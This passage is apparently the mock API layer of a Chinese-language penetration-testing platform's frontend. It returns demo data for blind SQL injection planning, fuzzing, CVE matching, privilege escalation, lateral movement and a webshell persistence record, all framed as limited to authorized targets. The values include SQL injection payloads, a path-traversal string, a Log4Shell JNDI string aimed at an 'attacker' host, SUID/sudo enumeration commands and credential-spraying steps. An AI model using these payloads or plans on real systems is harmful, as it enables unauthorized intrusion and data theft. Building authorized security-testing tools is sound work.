          status: "validating",
          value_score: 5,
          cost_score: 2,
          priority: 2.5,
          source: "generated",
          created_at: "2026-11-15T10:15:00Z",
          updated_at: "2026-11-15T10:16:00Z",
        },
        {
          id: 2,
          task_id: seg[1],
          statement: "该越权可横向枚举其它用户对象",
          rationale: "对象级越权常可遍历可预测 id",
          status: "open",
          value_score: 4,
          cost_score: 2,
          priority: 2.0,
          source: "generated",
          created_at: "2026-11-15T10:17:00Z",
          updated_at: "2026-11-15T10:17:00Z",
        },
      ],
    };
  }
  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "poc-verify" && m === "GET") {
    return {
      finding_id: Number(seg[2]) || 1,
      verdict: "partial",
      from_capture: true,
      passed: 3,
      total: 4,
      checks: [
        { name: "基于真实抓包", pass: true, hint: "" },
        { name: "请求方法完整", pass: true, hint: "" },
        { name: "目标 URL 完整", pass: true, hint: "" },
        { name: "含可复现的注入特征", pass: false, hint: "请求中未见明显 payload 特征，可能需手工补全触发点" },
      ],
      note: "离线就绪度核验；真实发包验证由引擎在授权范围内驱动。",
    };
  }
  if (path === "/blind/plan" && m === "POST") {
    return {
      type: "time",
      charset_range: { lo: 32, hi: 126 },
      bits_per_char: 8,
      max_len: 64,
      est_requests: 520,
      oracle_true: "响应延迟 > 阈值（如 SLEEP(3) 条件命中）",
      oracle_false: "响应未延迟",
      steps: [
        {
          phase: "length",
          index: 0,
          technique: "二分长度：IF(LENGTH((SELECT target_value)) > N, SLEEP(3), 0)",
          oracle: "命中则真，约 log2(maxLen) 次",
        },
        {
          phase: "char",
          index: 1,
          technique: "IF(ASCII(SUBSTRING((SELECT target_value),1,1)) > M, SLEEP(3), 0)",
          oracle: "对 M 做 [32,126] 二分，约 8 次定一个字符",
        },
      ],
      note: "离线规划；真实发包与自适应阈值由引擎驱动。仅限授权目标。",
    };
  }
  if (path === "/fuzz/cluster" && m === "POST") {
    return {
      total: 20,
      note: "偏离主流的小簇/慢簇多对应被触发的不同代码路径，优先人工复核。",
      clusters: [
        {
          status: 500,
          len_bucket: 1024,
          count: 1,
          sample_payloads: ["' OR SLEEP(5)-- -"],
          avg_millis: 5200,
          anomaly: true,
          share: 0.05,
        },
        {
          status: 403,
          len_bucket: 128,
          count: 2,
          sample_payloads: ["../../etc/passwd"],
          avg_millis: 90,
          anomaly: true,
          share: 0.1,
        },
        {
          status: 200,
          len_bucket: 32,
          count: 17,
          sample_payloads: ["test"],
          avg_millis: 80,
          anomaly: false,
          share: 0.85,
        },
      ],
    };
  }
  if (path === "/recon/plan" && m === "POST") {
    return {
      domain: "acme.test",
      note: "先被动后主动，被动阶段零接触。",
      steps: [
        {
          phase: "passive",
          name: "证书透明枚举",
          goal: "收集子域",
          technique: "crt.sh / censys",
          kb_query: "子域枚举",
        },
        {
          phase: "active",
          name: "爬取与 JS 端点抽取",
          goal: "挖隐藏 API",
          technique: "katana / linkfinder",
          kb_query: "端点发现",
        },
      ],
    };
  }
  if (path === "/cve/match" && m === "POST") {
    return {
      product: "log4j",
      version: "2.14.1",
      count: 1,
      note: "保守关键词匹配，需人工确认版本区间。",
      matches: [
        {
          cve: "CVE-2021-44228",
          product: "log4j",
          affected: "2.0-beta9 ~ 2.14.1",
          title: "Log4Shell JNDI 远程代码执行",
          severity: "critical",
          exploit: "注入 ${jndi:ldap://attacker/a}",
          kb_query: "不安全反序列化",
        },
      ],
    };
  }
  if (path === "/exploit/exec-plan" && m === "POST") {
    return {
      ready_count: 1,
      total: 2,
      note: "串行门控：每步需前置满足 + 高风险步人工确认。",
      steps: [
        {
          order: 1,
          stage: "立足点",
          action: "确认注入点",
          technique: "布尔盲注探测",
          precondition: "",
          outcome: "确认可注入",
          risk: "low",
          gate: "ready",
          require_confirm: false,
          note: "前置满足且已确认，可执行",
        },
        {
          order: 2,
          stage: "影响",
          action: "导出数据库",
          technique: "UNION 提取",
          precondition: "注入点已确认",
          outcome: "取得数据",
          risk: "high",
          gate: "await_confirm",
          require_confirm: true,
          note: "高风险步骤，需人工确认后才能执行",
        },
      ],
    };
  }
  if (path === "/privesc/plan" && m === "POST") {
    return {
      os: "linux",
      note: "仅供授权测试；执行前记录基线。",
      items: [
        { category: "SUID", check: "find / -perm -4000 -type f 2>/dev/null", vector: "SUID 二进制匹配 GTFOBins 提权" },
        { category: "sudo", check: "sudo -l", vector: "可免密/可被滥用的 sudo 命令" },
      ],
    };
  }
  if (seg[0] === "tasks" && seg[2] === "lateral" && m === "GET") {
    return {
      cred_count: 2,
      host_count: 3,
      pivot_findings: ["SSRF via redirect"],
      note: "离线规划；横移仅限授权网段。",
      steps: [
        {
          phase: "凭据复用",
          action: "用已捕获凭据对邻接服务做喷洒/重放",
          basis: "2 份可复用凭据",
          technique: "password spraying / cookie 重放",
        },
        {
          phase: "支点建立",
          action: "经漏洞建立内网通道",
          basis: "可用支点：SSRF via redirect",
          technique: "SSRF 打隧道或 gopher 打内网服务",
        },
      ],
    };
  }
  if (seg[0] === "tasks" && seg[2] === "authz-surface" && m === "GET") {
    return {
      count: 1,
      note: "从证据中抽取带对象 id 的端点；逐个做越权测试。",
      endpoints: [
        {
          url: "https://app.acme.test/api/orders/1024",
          id_tokens: ["1024"],
          source_finding: "IDOR 订单越权",
          tests: [
            "BOLA 横向：换他人 id 看是否返回他人数据",
            "BFLA 纵向：低权账号访问高权功能端点",
            "id 遍历：小范围遍历检测批量越权",
          ],
        },
      ],
    };
  }
  if (seg[0] === "tasks" && seg[2] === "attack-mitre" && m === "GET") {
    return {
      mapped: 1,
      tactics: [
        { tactic: "Credential Access", count: 1 },
        { tactic: "Discovery", count: 1 },
      ],
      items: [
        {
          finding_id: "30",
          name: "SSRF via redirect",
          vulnclass: "SSRF",
          severity: "high",
          tags: [
            { tactic: "Discovery", technique_id: "T1046", technique: "Network Service Discovery" },
            { tactic: "Credential Access", technique_id: "T1552.005", technique: "Cloud Instance Metadata API" },
          ],
        },
      ],
    };
  }
  if (seg[0] === "tasks" && seg[2] === "target-scope" && seg[3] === "check" && m === "GET") {
    return { target: "app.acme.test", in_scope: true, reason: "在范围内" };
  }
  if (seg[0] === "tasks" && seg[2] === "target-scope" && m === "GET") {
    return {
      rules: [
        {
          id: 1,
          task_id: seg[1],
          kind: "allow",
          pattern: ".acme.test",
          note: "授权域",
          created_at: "2026-11-15T09:00:00Z",
        },
        {
          id: 2,
          task_id: seg[1],
          kind: "deny",
          pattern: "admin.acme.test",
          note: "排除生产后台",
          created_at: "2026-11-15T09:01:00Z",
        },
      ],
    };
  }
  if (seg[0] === "tasks" && seg[2] === "persistence" && m === "GET") {
    return {
      active: 1,
      marks: [
        {
          id: 1,
          task_id: seg[1],
          host: "app.acme.test",
          kind: "webshell",
          location: "/uploads/x.php",
          cleanup: "rm /uploads/x.php",
          status: "active",
          created_at: "2026-11-15T10:40:00Z",
          updated_at: "2026-11-15T10:40:00Z",
        },
      ],
    };
  }

  // ── 通知推送：meta 是对象（含 kinds 数组），读兜底的 {} 会让 kinds.find 崩。──
  if (path === "/notify/meta" && m === "GET") {
    return {
      kinds: [
        { kind: "dingtalk", default_rate_per_min: 20, secret_keys: ["secret"] },
        { kind: "feishu", default_rate_per_min: 20, secret_keys: ["secret"] },
        { kind: "wecom", default_rate_per_min: 20, secret_keys: [] },
        { kind: "webhook", default_rate_per_min: 60, secret_keys: ["token"] },
      ],
      enabled: true,
      public_base_url: "",
      digest_interval_min: "30",
      defaults: { digest_interval_min: 30 },
      stats: { channels: 0, channels_on: 0, pending: 0, failed: 0, sent_today: 0, backlog_age_ms: 0 },
    };
  }
  if (path === "/notify/channels" && m === "GET") return { channels: [] };
  if (path === "/notify/deliveries" && m === "GET") return { items: [], total: 0, page: 1, page_size: 20 };

  // ── 订阅代理池（内置 mihomo 核）：读接口给演示数据，写接口走兜底 ──
  if (path === "/proxy/pool/status" && m === "GET") {
    return {
      enabled: true,
      waf_switch: true,
      running: true,
      local_proxy: "socks5://127.0.0.1:7899",
      sub_count: 1,
      node_count: 519,
    };
  }
  if (path === "/proxy/pool/subscriptions" && m === "GET") {
    return {
      subscriptions: [
        {
          id: 1,
          name: "演示订阅",
          url: "https://sub.example.com/c/?token=demo",
          enabled: true,
          node_count: 519,
          last_fetched: new Date().toISOString(),
          note: "",
          created_at: new Date().toISOString(),
        },
      ],
    };
  }
  if (path === "/proxy/pool/nodes" && m === "GET") {
    return {
      ok: true,
      current: "🇺🇸美国 广播IP 22",
      nodes: [
        { name: "🇺🇸美国 广播IP 22", type: "Trojan", delay_ms: 182, alive: true, current: true },
        { name: "🇳🇱荷兰 广播IP 1.61", type: "Vless", delay_ms: 243, alive: true, current: false },
        { name: "🇯🇵日本 BGP", type: "Shadowsocks", delay_ms: 310, alive: true, current: false },
        { name: "🇸🇬新加坡 直连", type: "Hysteria2", delay_ms: 0, alive: false, current: false },
      ],
    };
  }

  if (path === "/proxy/pool/settings") {
    if (m === "POST") {
      const hi = Number(b.health_interval_s) || 0;
      const pi = Number(b.pull_interval_s) || 0;
      return {
        ok: true,
        health_interval_s: hi > 0 ? hi : 300,
        pull_interval_s: pi > 0 ? pi : 1800,
      };
    }
    return { ok: true, health_interval_s: 300, pull_interval_s: 1800 };
  }

  if (path === "/proxy/pool/traffic" && m === "GET") {
    return {
      ok: true,
      total_up: 3_412_880,
      total_down: 48_221_904,
      nodes: [
        { name: "🇺🇸美国 广播IP 22", up: 2_210_440, down: 31_882_112 },
        { name: "🇳🇱荷兰 广播IP 1.61", up: 902_180, down: 12_441_020 },
        { name: "🇯🇵日本 BGP", up: 300_260, down: 3_898_772 },
      ],
    };
  }

  // ── 配置同步 ──
  if (path === "/config-sync/status" || path === "/config-sync/settings") {
    return {
      enabled: true,
      endpoint: "https://example.com/vxsync/sync.php",
      has_token: true,
      has_passphrase: true,
      slot: "default",
      auto: false,
      include_knowledge: false,
      include_vuln: false,
      include_runtime: false,
      last_push: "2026-11-16T06:40:00Z",
      last_pull: "",
      tables: 25,
      local_size: 184_320,
      local_hash: "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2",
      remote_size: 184_320,
      remote_hash: "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2",
      remote_updated: "2026-11-16T06:40:00Z",
      remote_chunks: 1,
      remote_reachable: true,
      in_sync: true,
    };
  }
  if (path === "/config-sync/test") return { ok: true };
  if (path === "/config-sync/push") return { job: "push-mock0001" };
  if (path === "/config-sync/pull") return { job: "pull-mock0001" };
  if (path === "/config-sync/progress") {
    return {
      id: "push-mock0001",
      kind: "push",
      phase: "完成",
      done: 1,
      total: 1,
      skipped: 0,
      bytes: 184_320,
      bytes_total: 184_320,
      speed_bps: 1_240_000,
      finished: true,
      ok: true,
      summary: "已同步 1 个分片（跳过未变化 0 个），配置约 180.0 KB",
      started_at: "2026-11-16T06:40:00Z",
      updated_at: "2026-11-16T06:40:02Z",
    };
  }

  // ── 写操作兜底：成功但不落库 ──
  if (["POST", "PUT", "PATCH", "DELETE"].includes(m)) return { ok: true };

  // ── 读兜底：集合类给 []，其余 {} ──
  return /(\/(tasks|profiles|conversations|rules|history|projects|tokens|agents|servers|skills|tools|findings|intents)s?$)|s$/.test(
    path,
  )
    ? []
    : {};
}
